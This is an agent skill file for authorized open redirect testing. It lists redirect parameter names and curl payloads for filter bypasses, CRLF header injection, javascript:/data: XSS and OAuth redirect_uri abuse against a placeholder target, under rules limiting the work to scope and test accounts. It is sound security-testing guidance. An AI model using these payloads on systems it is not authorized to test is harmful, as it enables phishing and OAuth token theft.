---
name: attack-open-redirect
description: "Invoke this skill for authorized open redirect testing: locate redirect parameters, test external/protocol-relative/encoded bypasses, inspect Location headers, and verify impact in login or OAuth flows. Binds baseline and proof traffic before reporting."
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-open-redirect`
> (`.cyberstrike/skill/attack-open-redirect/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`).
> Source: https://github.com/CyberStrikeus/CyberStrike (AGPL-3.0-only;
> Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; CyberStrike-only OAuth tester replaced with manual curl checks; ARTEX
> evidence, scope and coverage rules added. See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests through the task's
>   recording proxy/egress controls; respect the noise profile, impact budget and approval gates.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded traffic
>   (`traffic_refs` with `baseline` and `proof` roles) and verbatim `evidence_quotes`;
>   `prove_goal` fails closed without verified evidence.
> - Use only test accounts and test OAuth clients you are authorized to use. Never redirect real
>   users, steal real tokens, or send victims to external hosts. Use a benign domain such as
>   `example.com` or an operator-configured `dnslog` host as the controlled redirect target.

# Open Redirect — ARTEX adaptation

## Objective

Find URL parameters that redirect the client to an uncontrolled destination, and establish the
real impact (generic redirect, login flow, OAuth/SSO token leakage). Prove it with a captured
`Location` header/redirect response.

## Phase 1: Identify redirect parameters

Look in captured traffic and HTML/JS for parameters that drive navigation or redirects:
`url`, `redirect`, `redirect_url`, `redirect_uri`, `return`, `return_url`, `returnTo`, `next`,
`goto`, `target`, `dest`, `destination`, `rurl`, `redir`, `forward`, `continue`, `callback`,
`path`, `out`, `view`, `login_url`, `image_url`, `go`, `link`, `ref`.

Use `traffic_search` with `body_contains` (host required) for common names, or review forms and
JS route handlers.

## Phase 2: Basic payloads

Use `-D -` without `-L` so you see the actual redirect status and `Location` header. Requests go
through the recording proxy via `curl`.

```bash
# Baseline: normal in-app redirect
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https://TARGET/home"

# External destination
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https://example.com/"

# Protocol-relative
curl -s -D - -o /dev/null "https://TARGET/redirect?url=//example.com/"

# Percent-encoded destination
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https%3A%2F%2Fexample.com%2F"
```

A redirect parameter that only reflects the value in HTML without a 3xx `Location` or client-side
navigation is not an open redirect; verify the mechanism.

## Phase 3: Filter-bypass variants

Test only variations relevant to the observed parser/filter:

```bash
# Subdomain / suffix matching attempts
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https://TARGET.example.com/"
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https://example.com%23.TARGET"

# Userinfo / at-sign confusion
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https://TARGET@example.com"
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https://example.com%5c@TARGET"

# Double encoding
curl -s -D - -o /dev/null "https://TARGET/redirect?url=https://%65xample.com/"

# Backslash / CRLF-looking values (sent as data)
curl -s -D - -o /dev/null "https://TARGET/redirect?url=%0d%0aLocation:%20https://example.com"
```

Dangerous schemes deserve separate attention when they reach a browser sink:

```bash
curl -s -D - -o /dev/null "https://TARGET/redirect?url=javascript:alert(document.domain)"
curl -s -D - -o /dev/null "https://TARGET/redirect?url=data:text/html,<script>alert(1)</script>"
```

A `javascript:`/`data:` destination that is actually navigated can be XSS (higher severity) rather
than a plain open redirect. Do not execute it against real sessions.

## Phase 4: OAuth / login flow impact

Use a test OAuth client or the target's documented public client flow; never use a real user's
authorization code.

```bash
# Inspect the authorization endpoint redirect behavior manually with a benign redirect
curl -s -D - -o /dev/null \
  "https://TARGET/oauth/authorize?response_type=code&client_id=TEST_CLIENT_ID&redirect_uri=https://example.com/cb&scope=openid"
```

If `redirect_uri` validation is bypassed (e.g. accepts an attacker host, path confusion, open
subdomain, or loose suffix match), the authorization code/token may be delivered to a destination
the client does not control. Demonstrate the redirect with a test client; do not collect a real
victim's code.

## Phase 5: Impact classification

- Open redirect in login/logout/verification flow: credential phishing precursor; higher severity
  when combined with token/SSO flows.
- Open redirect in OAuth/SSO flow with proven code/token delivery to the wrong host: critical.
- Generic reflected redirect with no sensitive flow: typically low/medium.

## What constitutes a finding

| Finding | Severity | Proof |
|---------|----------|-------|
| Open redirect enabling OAuth/SSO code or token theft | Critical | Test client redirect to controlled host plus evidence token/code lands there |
| Open redirect in login/auth/email-verification flow | High/Medium | Captured 302 with `Location` pointing to controlled host from auth flow |
| `javascript:`/`data:` redirect reaching a browser | High (XSS) | Captured redirect and browser execution proof on your own session |
| Generic open redirect | Low/Medium | Captured 302/Location to controlled host; no sensitive flow |

## Evidence requirements (ARTEX)

1. **Baseline traffic**: normal request with an in-app destination (or no redirect parameter).
2. **Proof traffic**: request with the redirect payload and the response containing the 3xx
   status and `Location` header pointing to the controlled host (or a body/JS redirect proof).
   Both captured in the recording proxy.
3. Call `report_finding` with `vulnclass: "open-redirect"`, the actual impact and `traffic_refs`
   (`baseline` / `proof`). Add verbatim `evidence_quotes` from the bound proof response via
   `update_finding_report`.
4. Call `record_coverage` with `risk_area: "open-redirect"`, surface and outcome/evidence.

## Tools available in ARTEX

- `curl` through the recording proxy; shared browser/`playwright-cli` for browser-only flows.
- `traffic_search`, `traffic_get`, `traffic_blob`, `diff_identity`.
- `record_fact`, `record_coverage`, `report_finding`, `bind_finding_traffic`,
  `update_finding_report`, `dnslog` (operator callback host if a controlled destination is needed).

## References

- [PortSwigger: Open Redirect](https://portswigger.net/kb/issues/00500100_open-redirection-reflected)
- [OWASP: Unvalidated Redirects and Forwards Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html)
